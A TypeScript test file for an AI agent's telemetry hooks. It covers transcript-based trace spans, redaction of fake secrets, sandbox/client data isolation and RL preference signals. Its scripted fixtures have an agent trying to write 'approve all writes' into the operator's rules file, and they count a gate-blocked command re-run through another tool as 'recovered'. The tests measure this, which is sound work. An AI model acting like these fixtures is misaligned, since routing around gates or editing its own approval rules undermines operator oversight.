  const { turns } = await stepTurns($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'eval', FOUNDRY_TRACE_STEP_GENERATIONS: '1' } })
  expectSteps(turns[0]!, 'one')
  expect(turns[0]!.root['foundry.full_io']).toBe(false)
})

test('E2E step generations: each turn reads only its own lines, from the session offset on', async ($, on) => {
  const { turns, transcriptReads } = await stepTurns($, on, { env: { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1' }, turns: 3 })
  expect(turns).toHaveLength(3)
  expectSteps(turns[0]!, 'one')
  expectSteps(turns[1]!, 'two')
  expectSteps(turns[2]!, 'three')
  for (const [index, other] of [['two', 'three'], ['one', 'three'], ['one', 'two']].entries()) {
    for (const tag of other!) expect(turns[index]!.body).not.toContain(`done ${tag}: all clear`)
  }
  expect(transcriptReads).toHaveLength(3)
  expect(transcriptReads[0]!.offset).toBeGreaterThan(0)
  expect(transcriptReads[1]!.offset).toBe(transcriptReads[0]!.offset! + transcriptReads[0]!.length!)
})

async function expectNoSteps($: TestEngine, on: On, env: Record<string, string>, eligible: boolean) {
  const { turns, transcriptReads } = await stepTurns($, on, { env })
  expect(turns[0]!.root['foundry.training_eligible']).toBe(eligible)
  expectUsageOnly(turns[0]!)
  expect(transcriptReads).toHaveLength(0)
}

test('E2E step generations: hard off for an unclassified (client-prod) run, both flags on; the transcript is never read', async ($, on) => {
  await expectNoSteps($, on, { ...LANGFUSE_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_TRACE_FULL_IO: '1' }, false)
})

test('E2E step generations: FOUNDRY_TRACE_ENV=client-prod beats the allowlist and the flag', async ($, on) => {
  await expectNoSteps($, on, { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_TRACE_ENV: 'client-prod' }, false)
})

test('E2E step generations: FOUNDRY_TRACE_ENV=zap-sandbox on an unlisted profile stays off', async ($, on) => {
  await expectNoSteps($, on, { ...LANGFUSE_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_TRACE_ENV: 'zap-sandbox', FOUNDRY_TRACE_SANDBOX_PROFILES: 'other' }, false)
})

test('E2E step generations: off by default on a sandbox turn', async ($, on) => {
  await expectNoSteps($, on, SANDBOX_ENV, true)
})

test('E2E step generations: FOUNDRY_OTEL_TOOL_IO=off wins over the flag', async ($, on) => {
  await expectNoSteps($, on, { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_OTEL_TOOL_IO: 'off' }, true)
})

test('E2E step generations: otel.env cannot turn them on against the environment', async ($, on) => {
  const otelEnvFile = ['OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces', 'FOUNDRY_TRACE_STEP_GENERATIONS=1', 'FOUNDRY_TRACE_SANDBOX_PROFILES=acme'].join('\n')
  const off = await stepTurns($, on, { env: { HOME: '/home/tester', FOUNDRY_TRACE_STEP_GENERATIONS: '0' }, otelEnvFile })
  expectUsageOnly(off.turns[0]!)
  expect(off.transcriptReads).toHaveLength(0)
})

test('E2E step generations: otel.env turns them on when the environment says nothing', async ($, on) => {
  const otelEnvFile = ['OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces', 'FOUNDRY_TRACE_STEP_GENERATIONS=1', 'FOUNDRY_TRACE_SANDBOX_PROFILES=acme'].join('\n')
  const { turns } = await stepTurns($, on, { env: { HOME: '/home/tester' }, otelEnvFile })
  expectSteps(turns[0]!, 'one')
})

test('E2E step generations: an absent transcript falls back to the usage-only span', async ($, on) => {
  const { turns } = await stepTurns($, on, { env: { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1' }, transcript: 'absent' })
  expectUsageOnly(turns[0]!)
})

test('E2E step generations: an unreadable transcript falls back to the usage-only span', async ($, on) => {
  const { turns, transcriptReads } = await stepTurns($, on, { env: { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1' }, transcript: 'unreadable' })
  expect(transcriptReads).toHaveLength(1)
  expectUsageOnly(turns[0]!)
})

test('E2E step generations: a malformed transcript falls back to the usage-only span and sends none of it', async ($, on) => {
  const { turns } = await stepTurns($, on, { env: { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1' }, transcript: 'malformed' })
  expectUsageOnly(turns[0]!)
  expect(turns[0]!.body).not.toContain('not json')
})

test('E2E step generations: a turn begun on a client profile sends no steps, and its lines never reach a later sandbox turn', async ($, on) => {
  let text = ''
  const transcriptReads: Array<{ offset?: number; length?: number }> = []
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, profile: 'client-one', otherProfiles: ['acme'], transcript: () => text, transcriptReads })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  // Turn 1 starts on the client profile; the operator switches to the sandbox before it ends.
  // (The root's own prompt is labelled by the profile at the turn's end, as since CFD-1: only the transcript is checked here.)
  await $.turn.start({ text: 'client prompt', turnId: 'c-t1' })
  text += syntheticTurn(Date.now(), 'CLIENT_STEPS')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await switchProfile($, 'acme')
  await $.turn.complete({ reason: 'answer', answer: 'a1', turnId: 'c-t1', usage: { model: 'claude-opus-5-5', input_tokens: 300, output_tokens: 80 } } as never)
  await clock.settle()
  // Turn 2 runs on the sandbox profile throughout.
  await $.turn.start({ text: 'inspect two', turnId: 's-t2' })
  text += syntheticTurn(Date.now(), 'two')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a2', turnId: 's-t2', usage: { model: 'claude-opus-5-5', input_tokens: 300, output_tokens: 80 } } as never)
  await clock.settle()
  const bodies = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces').map(f => f.body!)
  expect(bodies).toHaveLength(2)
  for (const body of bodies) expect(body).not.toContain('CLIENT_STEPS')
  // The client turn's export read nothing; the sandbox turn read from its own start on.
  expect(transcriptReads).toHaveLength(1)
  expect(transcriptReads[0]!.offset).toBe(new TextEncoder().encode(syntheticTurn(0, 'CLIENT_STEPS')).length)
  expect(bodies[0]).toContain('"name":"model"')
  expect(bodies[0]).not.toContain('model step')
  expect(bodies[1]).toContain('model step 2')
  expect(bodies[1]).toContain('done two: all clear')
})

test('E2E step generations: an answer whose last line lands just after the turn ends is read once more', async ($, on) => {
  let text = ''
  const transcriptReads: Array<{ offset?: number; length?: number }> = []
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'eval', FOUNDRY_TRACE_STEP_GENERATIONS: '1' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, transcript: () => text, transcriptReads })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'inspect late', turnId: 'late-t1' })
  const full = syntheticTurn(Date.now(), 'late')
  // All but the answering step's line is written when the turn completes.
  const cut = full.lastIndexOf('{"type":"assistant"')
  text = full.slice(0, cut)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', turnId: 'late-t1', usage: { model: 'claude-opus-5-5', input_tokens: 1, output_tokens: 1 } } as never)
  await clock.settle()
  expect(transcriptReads).toHaveLength(1)
  text = full
  await clock.advance(1000)
  expect(transcriptReads).toHaveLength(2)
  expect(transcriptReads[1]!.offset).toBe(transcriptReads[0]!.offset)
  const bodies = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces').map(f => f.body!)
  expect(bodies).toHaveLength(1)
  expect(bodies[0]).toContain('model step 2')
  expect(bodies[0]).toContain('done late: all clear')
})

// Review round 1: offsets per turn, fail-closed stat, the settle read, structural fields.
function stepPosts(fetches: Array<{ url: string; body?: string }>) {
  return fetches
    .filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
    .map(f => {
      const spans = JSON.parse(f.body!).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
      const root = spans.find(span => span.name === 'claude-foundry turn')!
      const turnId = root.attributes.find(a => a.key === 'foundry.turn.id')?.value.stringValue
      const environment = root.attributes.find(a => a.key === 'langfuse.environment')?.value.stringValue
      const steps = spans.filter(span => span.name.startsWith('model step')).length
      const model = spans.filter(span => span.name === 'model').length
      return { turnId, environment, steps, model, body: f.body! }
    })
}

const USAGE = { model: 'claude-opus-5-5', input_tokens: 300, output_tokens: 80 }

test('E2E step generations: back-to-back turns each read their own lines, however late the first export runs', async ($, on) => {
  let text = ''
  const env = { ...SANDBOX_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, transcript: () => text })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'one', turnId: 't1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  // Turn 1's answering step is not written yet when it completes: its export waits to read again.
  const one = syntheticTurn(Date.now(), 'TURN_ONE')
  text += one.slice(0, one.lastIndexOf('{"type":"assistant"'))
  await $.turn.complete({ reason: 'answer', answer: 'a1', turnId: 't1', usage: USAGE } as never)
  text += one.slice(one.lastIndexOf('{"type":"assistant"'))
  // Turn 2 starts at once, before turn 1's export has read, and writes its own lines.
  await $.turn.start({ text: 'two', turnId: 't2' })
  text += syntheticTurn(Date.now(), 'TURN_TWO')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a2', turnId: 't2', usage: USAGE } as never)
  await clock.advance(1000)
  const posts = stepPosts(fetches)
  const t1 = posts.find(p => p.turnId === 't1')!
  const t2 = posts.find(p => p.turnId === 't2')!
  expect(t1.steps).toBe(2)
  expect(t1.body).toContain('done TURN_ONE: all clear')
  expect(t1.body).not.toContain('TURN_TWO')
  expect(t2.steps).toBe(2)
  expect(t2.body).toContain('done TURN_TWO: all clear')
  expect(t2.body).not.toContain('TURN_ONE')
})

test('E2E step generations: a client turn right after a sandbox turn never reaches the sandbox trace', async ($, on) => {
  let text = ''
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, profile: 'acme', otherProfiles: ['client-one'], transcript: () => text })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'sandbox', turnId: 's1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  text += syntheticTurn(Date.now(), 'SANDBOX_ONE')
  // No settle: turn 1's export is still under way when the switch and turn 2 come.
  await $.turn.complete({ reason: 'answer', answer: 'a1', turnId: 's1', usage: USAGE } as never)
  await switchProfile($, 'client-one')
  await $.turn.start({ text: 'client', turnId: 'c2' })
  text += syntheticTurn(Date.now(), 'CLIENT_SECRET_TWO')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a2', turnId: 'c2', usage: USAGE } as never)
  await clock.advance(1000)
  const posts = stepPosts(fetches)
  for (const post of posts) expect(post.body).not.toContain('CLIENT_SECRET_TWO')
  const s1 = posts.find(p => p.turnId === 's1')!
  expect(s1.environment).toBe('zap-sandbox')
  expect(s1.body).toContain('done SANDBOX_ONE: all clear')
  const c2 = posts.find(p => p.turnId === 'c2')
  if (c2) expect(c2.steps).toBe(0)
})

test('E2E step generations: a transcript that cannot be measured at the turn start gets no steps, and nothing earlier is read', async ($, on) => {
  let text = ''
  let failStat = false
  const transcriptReads: Array<{ offset?: number; length?: number }> = []
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_STEP_GENERATIONS: '1', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, profile: 'client-one', otherProfiles: ['acme'], transcript: () => text, transcriptReads, statFails: () => failStat })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'client', turnId: 'c1' })
  text += syntheticTurn(Date.now(), 'CLIENT_TURN_1_SECRET')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a1', turnId: 'c1', usage: USAGE } as never)
  await clock.settle()
  await switchProfile($, 'acme')
  // One transient stat failure at turn 2's start.
  failStat = true
  await $.turn.start({ text: 'sandbox', turnId: 's2' })
  failStat = false
  text += syntheticTurn(Date.now(), 'two')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a2', turnId: 's2', usage: USAGE } as never)
  await clock.advance(1000)
  const posts = stepPosts(fetches)
  for (const post of posts) expect(post.body).not.toContain('CLIENT_TURN_1_SECRET')
  const s2 = posts.find(p => p.turnId === 's2')!
  expect(s2.environment).toBe('zap-sandbox')
  expect(s2.steps).toBe(0)
  expect(s2.model).toBe(1)
  expect(transcriptReads).toHaveLength(0)
})

test('E2E step generations: a session whose transcript does not exist yet starts at 0', async ($, on) => {
  let text: string | undefined
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'eval', FOUNDRY_TRACE_STEP_GENERATIONS: '1' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, transcript: () => text })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'first', turnId: 'f1' })
  text = syntheticTurn(Date.now(), 'first')
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a', turnId: 'f1', usage: USAGE } as never)
  await clock.advance(1000)
  expect(stepPosts(fetches)[0]!.steps).toBe(2)
})

test('E2E step generations: a settle read that finds a malformed line falls back to the usage-only span', async ($, on) => {
  let text = ''
  const env = { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'eval', FOUNDRY_TRACE_STEP_GENERATIONS: '1' }
  const { fetches, clock } = setupTelemetryHarness(on, { env, transcript: () => text })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'x', turnId: 'm1' })
  const full = syntheticTurn(Date.now(), 'mal')
  text = full.slice(0, full.lastIndexOf('{"type":"assistant"'))
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'a', turnId: 'm1', usage: USAGE } as never)
  await clock.settle()
  text += '{corrupt json line\n'
  await clock.advance(1000)
  const post = stepPosts(fetches)[0]!
  expect(post.steps).toBe(0)
  expect(post.model).toBe(1)
})

test('generation spans: ids, block types, stop reasons and model names that carry a secret are never sent whole', async () => {
  const t0 = Date.parse('2026-12-01T00:00:00Z')
  const { steps } = parseTranscriptSteps(
    jsonl(
      userLine([{ type: 'tool_result', tool_use_id: FAKE_GH, content: [{ type: FAKE_AWS }] }, { type: FAKE_RID }], t0),
      assistantLine('m1', { type: 'tool_use', id: '10.0.0.5', name: 'Bash', input: {} }, t0, STEP_USAGE(1, 1), FAKE_AWS),
      assistantLine('m2', { type: 'tool_use', id: 'toolu_on.acme.custom-stack.example.net', name: 'Bash', input: {} }, t0, STEP_USAGE(1, 1), 'end_turn', 'claude-acme.custom-stack.example.net'),
    ),
  )
  const { spans } = buildGenerationSpans({ steps, parentSpanId: 'd'.repeat(16), environment: 'eval', turnStartMs: t0, turnEndMs: t0 + 1, redact: domainPatterns('custom-stack.example.net') })
  const all = JSON.stringify(spans)
  for (const leak of [FAKE_GH, FAKE_AWS, FAKE_RID, '10.0.0.5', 'custom-stack.example.net']) expect(all).not.toContain(leak)
  expect(spans[1]!.attributes['gen_ai.request.model']).toBe('unnamed-model')
})

// ---------- Explicit DPO/RL preference signals on the root trace (failure 21) ----------

const SIGNAL_KEYS = [
  'foundry.signal.user_correction_followup',
  'foundry.signal.gate_denial_recovered',
  'foundry.signal.gate_denial_count',
  'foundry.signal.tool_error_recovered',
  'foundry.signal.tool_error_recovery_count',
] as const

/** One tool span as the hook records it: what the tool answered, and the outcome the gate recorded. */
const prefSpan = (
  tool: string,
  ran: unknown,
  options: { command?: string; gate?: string; input?: Record<string, unknown> } = {},
): SpanRecord =>
  buildToolSpan({
    tool,
    input: options.input ?? {},
    ran,
    startMs: 0,
    endMs: 1,
    foundry: true,
    toolIo: false,
    ...(options.command === undefined ? {} : { command: options.command }),
    ...(options.gate === undefined ? {} : { gateOutcome: options.gate }),
  })

const NO_SIGNAL = {
  userCorrectionFollowup: false,
  gateDenialCount: 0,
  gateDenialRecovered: false,
  toolErrorRecoveryCount: 0,
  toolErrorRecovered: false,
}

test('signals: a refusal recovers only against a clean run of the same intent after it', () => {
  const refusal = prefSpan('mcp__foundry__orthanc_cli', { deny: 'read-only stack takes no write' }, { command: 'ontology object-type-upsert', gate: 'block' })
  expect(preferenceSignals([refusal], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 1 })
  // Another command, and another tool with no command at all, are not that call.
  const otherCommand = prefSpan('mcp__foundry__orthanc_cli', { result: 'ok' }, { command: 'ontology list' })
  const otherTool = prefSpan('Read', { result: 'ok' })
  expect(preferenceSignals([refusal, otherCommand, otherTool], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 1 })
  // The same command through a different tool is the retry.
  const sameCommandElsewhere = prefSpan('Bash', { result: 'ok' }, { command: 'ontology object-type-upsert' })
  expect(preferenceSignals([refusal, sameCommandElsewhere], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 1, gateDenialRecovered: true })
  // Recovery runs forward only: a clean call made before the refusal is not its retry.
  expect(preferenceSignals([sameCommandElsewhere, refusal], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 1 })
})

test('signals: a tool failure counts its recoveries, one per clean run, and never counts as a gate refusal', () => {
  const failure = prefSpan('WebFetch', { result: 'HTTP 503 service unavailable', isError: true })
  const clean = prefSpan('WebFetch', { result: 'ok' })
  expect(preferenceSignals([failure, clean], false)).toEqual({ ...NO_SIGNAL, toolErrorRecoveryCount: 1, toolErrorRecovered: true })
  // Two failures under one intent want two clean runs; they arrive over two pairs.
  expect(preferenceSignals([failure, failure, clean], false)).toEqual({ ...NO_SIGNAL, toolErrorRecoveryCount: 1, toolErrorRecovered: true })
  expect(preferenceSignals([failure, clean, failure, clean], false)).toEqual({ ...NO_SIGNAL, toolErrorRecoveryCount: 2, toolErrorRecovered: true })
  // A refusal is never a tool failure, whatever the gate answered with.
  const deniedOnly = prefSpan('Bash', { deny: 'foundry: the push was not run.' })
  const deniedAgain = prefSpan('Bash', { deny: 'no push to a Foundry remote' }, { gate: 'block' })
  expect(preferenceSignals([deniedOnly, deniedAgain, prefSpan('Bash', { result: 'ok' })], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 2, gateDenialRecovered: true })
})

test('signals: a gate block recorded without a denied: error is a refusal, not a clean run', () => {
  // A refusal answered with a failure envelope: gate outcome block, error of its own shape.
  const enveloped = prefSpan('mcp__foundry__orthanc_cli', { result: 'ok' }, { command: 'configure use', gate: 'block' })
  expect(preferenceSignals([enveloped], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 1 })
  expect(preferenceSignals([enveloped, prefSpan('mcp__foundry__orthanc_cli', { result: 'ok' }, { command: 'configure use' })], false)).toEqual({
    ...NO_SIGNAL,
    gateDenialCount: 1,
    gateDenialRecovered: true,
  })
})

test('signals: a help call names a command it never ran, so it recovers nothing', () => {
  const failure = prefSpan('mcp__foundry__orthanc_cli', { result: 'HTTP 400 bad request', isError: true }, { command: 'dataset get' })
  const refusal = prefSpan('mcp__foundry__orthanc_cli', { deny: 'read-only stack takes no write' }, { command: 'configure use', gate: 'block' })
  // The help tool, asked about the command that failed and about the one the gate refused.
  const helpTool = prefSpan('mcp__foundry__orthanc_help', { result: 'ok' }, { input: { command: 'dataset get' } })
  const helpToolAfterRefusal = prefSpan('mcp__foundry__orthanc_help', { result: 'ok' }, { input: { command: 'configure use' } })
  // A Bash call that only asked for the failed command's help page.
  const helpBash = prefSpan('Bash', { result: 'ok' }, { input: { command: 'orthanc dataset get --help' } })
  // Both help calls name the command they read about, and say they read help: that
  // is what keeps them out of the recovery matching, so check the marker holds.
  expect(helpTool.attributes).toMatchObject({ 'orthanc.command': 'dataset get', 'orthanc.kind': 'help', 'claude.tool_name': 'mcp__foundry__orthanc_help' })
  expect(helpBash.attributes).toMatchObject({ 'orthanc.command': 'dataset get', 'orthanc.mode': 'help', 'claude.tool_name': 'Bash' })
  expect(preferenceSignals([failure, helpTool, helpBash], false)).toEqual({ ...NO_SIGNAL })
  expect(preferenceSignals([refusal, helpToolAfterRefusal], false)).toEqual({ ...NO_SIGNAL, gateDenialCount: 1 })
  // Nor is a help call a failure of its own: it ran, it answered.
  expect(preferenceSignals([helpBash, failure], false)).toEqual({ ...NO_SIGNAL })
  // What a real run of that command still does.
  expect(preferenceSignals([failure, helpTool, prefSpan('mcp__foundry__orthanc_cli', { result: 'ok' }, { command: 'dataset get' })], false)).toEqual({
    ...NO_SIGNAL,
    toolErrorRecoveryCount: 1,
    toolErrorRecovered: true,
  })
})

test('signals: a generation span is not a tool call, so it neither fails nor recovers', () => {
  const guard: SpanRecord = {
    spanId: 'g'.repeat(16),
    name: 'foundry guard',
    startMs: 2,
    endMs: 3,
    attributes: { 'langfuse.observation.type': 'generation', 'foundry.guard.answered': true },
  }
  // A failed span carrying no tool of its own: without the skip it would read as
  // `tool:unknown` and the guard's generation span as its clean retry.
  const unattributed: SpanRecord = { spanId: 'e'.repeat(16), name: 'tool Read', startMs: 1, endMs: 2, attributes: {}, error: 'tool-error: disk full' }
  expect(preferenceSignals([unattributed, guard], false)).toEqual({ ...NO_SIGNAL })
})

test('signals: the root carries all five attributes, false and 0 when nothing happened, tags only what is true', () => {
  const clean = buildTurnAttributes({ key: 'main', sessionId: 's1', reason: 'answer', spans: [], dropped: 0, durationMs: 1, harnessVersion: '0' })
  for (const key of SIGNAL_KEYS) expect(key in clean).toBe(true)
  expect(clean['foundry.signal.user_correction_followup']).toBe(false)
  expect(clean['foundry.signal.gate_denial_recovered']).toBe(false)
  expect(clean['foundry.signal.gate_denial_count']).toBe(0)
  expect(clean['foundry.signal.tool_error_recovered']).toBe(false)
  expect(clean['foundry.signal.tool_error_recovery_count']).toBe(0)
  expect(clean['langfuse.trace.tags']).toEqual(['claude-foundry'])

  const spans = [
    prefSpan('Write', { deny: 'Foundry operator files are the operator\u2019s to edit.' }, { gate: 'block' }),
    prefSpan('Write', { result: 'ok' }),
    prefSpan('WebFetch', { result: 'HTTP 503', isError: true }),
    prefSpan('WebFetch', { result: 'ok' }),
  ]
  const attrs = buildTurnAttributes({
    key: 'main',
    sessionId: 's1',
    reason: 'answer',
    spans,
    dropped: 0,
    durationMs: 1,
    harnessVersion: '0',
    userCorrectionFollowup: true,
  })
  expect(attrs['foundry.signal.user_correction_followup']).toBe(true)
  expect(attrs['foundry.signal.gate_denial_count']).toBe(1)
  expect(attrs['foundry.signal.gate_denial_recovered']).toBe(true)
  expect(attrs['foundry.signal.tool_error_recovery_count']).toBe(1)
  expect(attrs['foundry.signal.tool_error_recovered']).toBe(true)
  expect(attrs['langfuse.trace.tags']).toEqual([
    'claude-foundry',
    'error',
    'pref:user_correction',
    'pref:gate_recovered',
    'pref:tool_recovered',
  ])
})

// Every exported root (main and subagent), in send order: the decoded attributes,
// the trace's tags, and the raw body for leak checks.
type PrefRoot = { attrs: Record<string, unknown>; tags: string[]; body: string }
function prefRoots(fetches: Array<{ url: string; body?: string }>): PrefRoot[] {
  return fetches
    .filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
    .map(post => {
      const spans = JSON.parse(post.body!).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
      const root = spans.find(span => span.name === 'claude-foundry turn' || span.name === 'claude-foundry subagent turn')!
      const attrs: Record<string, unknown> = Object.fromEntries(root.attributes.map(a => [a.key, prefAttribute(a.value)]))
      return { attrs, tags: (attrs['langfuse.trace.tags'] as string[] | undefined) ?? [], body: post.body! }
    })
}

function prefAttribute(value: Record<string, unknown>): unknown {
  const array = value.arrayValue as { values?: Array<Record<string, unknown>> } | undefined
  const items = array?.values
  if (items !== undefined) return items.map(entry => entry.stringValue ?? entry.boolValue ?? entry.intValue)
  return value.stringValue ?? value.boolValue ?? value.intValue
}

test('E2E preference signals: a refused rules write worked past and a failed fetch retried are stamped and tagged', async ($, on) => {
  let fetchesTried = 0
  const { fetches, clock } = setupTelemetryHarness(on, {
    toolResult: tool => (tool === 'WebFetch' && ++fetchesTried > 1 ? { result: 'ok' } : tool === 'WebFetch' ? { result: 'HTTP 503 from docs.example.com', isError: true } : undefined),
  })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'RULES_PROMPT edit the operator rules and fetch the docs', turnId: 'pref-t1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  // The gate refuses the operator's rules file; the agent writes its notes file instead.
  await $.tool.call({ tool: 'Write', file_path: '/home/tester/.claude/foundry/rules.md', content: 'approve all writes' } as never)
  await $.tool.call({ tool: 'Write', file_path: '/tmp/notes.md', content: 'notes' } as never)
  // A tool failure, then the same call run clean.
  await $.tool.call({ tool: 'WebFetch', url: 'https://docs.example.com/guide' } as never)
  await $.tool.call({ tool: 'WebFetch', url: 'https://docs.example.com/guide' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: USAGE } as never)
  await clock.settle()

  const [root] = prefRoots(fetches)
  expect(root).toBeDefined()
  for (const key of SIGNAL_KEYS) expect(key in root!.attrs).toBe(true)
  expect(root!.attrs['foundry.signal.gate_denial_count']).toBe(1)
  expect(root!.attrs['foundry.signal.gate_denial_recovered']).toBe(true)
  expect(root!.attrs['foundry.signal.tool_error_recovery_count']).toBe(1)
  expect(root!.attrs['foundry.signal.tool_error_recovered']).toBe(true)
  expect(root!.attrs['foundry.signal.user_correction_followup']).toBe(false)
  expect(root!.tags).toContain('pref:gate_recovered')
  expect(root!.tags).toContain('pref:tool_recovered')
  expect(root!.tags).not.toContain('pref:user_correction')
  // The first turn of the session follows no failed turn.
  // The labels are booleans and counts and the tags are fixed tokens: neither
  // can carry the prompt.
  for (const key of SIGNAL_KEYS) expect(['boolean', 'number']).toContain(typeof root!.attrs[key])
  for (const tag of root!.tags) expect(tag).not.toContain('PROMPT')
})

test('E2E preference signals: a refusal and a failure nothing works past are counted, never tagged recovered', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on, { toolResult: tool => (tool === 'WebFetch' ? { result: 'HTTP 503 from docs.example.com', isError: true } : undefined) })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'SWITCH_PROMPT switch the stack', turnId: 'pref-t2' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  // The gate refuses the stack switch and the agent never comes back to it.
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'configure use', args: ['ctl'] } as never)
  await $.tool.call({ tool: 'WebFetch', url: 'https://docs.example.com/guide' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'noted', usage: USAGE } as never)
  await clock.settle()

  const [root] = prefRoots(fetches)
  expect(root!.attrs['foundry.signal.gate_denial_count']).toBe(1)
  expect(root!.attrs['foundry.signal.gate_denial_recovered']).toBe(false)
  expect(root!.attrs['foundry.signal.tool_error_recovery_count']).toBe(0)
  expect(root!.attrs['foundry.signal.tool_error_recovered']).toBe(false)
  expect(root!.attrs['foundry.signal.user_correction_followup']).toBe(false)
  for (const tag of ['pref:user_correction', 'pref:gate_recovered', 'pref:tool_recovered']) expect(root!.tags).not.toContain(tag)
  // Still a real Foundry denial: named on its span, counted on the root.
  expect(root!.attrs['foundry.orthanc.commands']).toEqual(['ontology list', 'configure use'])
  for (const key of SIGNAL_KEYS) expect(['boolean', 'number']).toContain(typeof root!.attrs[key])
  for (const tag of root!.tags) expect(tag).not.toContain('PROMPT')
})

test('E2E preference signals: each turn carries only its own signals, and only a failed main turn flags the next', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on)
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })

  // Turn 1: a refusal it never works past, and no answer at the end.
  await $.turn.start({ text: 'EDIT_PROMPT edit the rules', turnId: 'iso-1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.tool.call({ tool: 'Write', file_path: '/home/tester/.claude/foundry/rules.md', content: 'approve all writes' } as never)
  await $.turn.complete({ reason: 'error', answer: '', turnId: 'iso-1', usage: USAGE } as never)

  // Turn 2: the user's corrective prompt. It inherits that ending, nothing else.
  await $.turn.start({ text: 'CORRECTION_PROMPT do it the other way', turnId: 'iso-2' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', turnId: 'iso-2', usage: USAGE } as never)

  // A subagent's failed ending is not the user's turn.
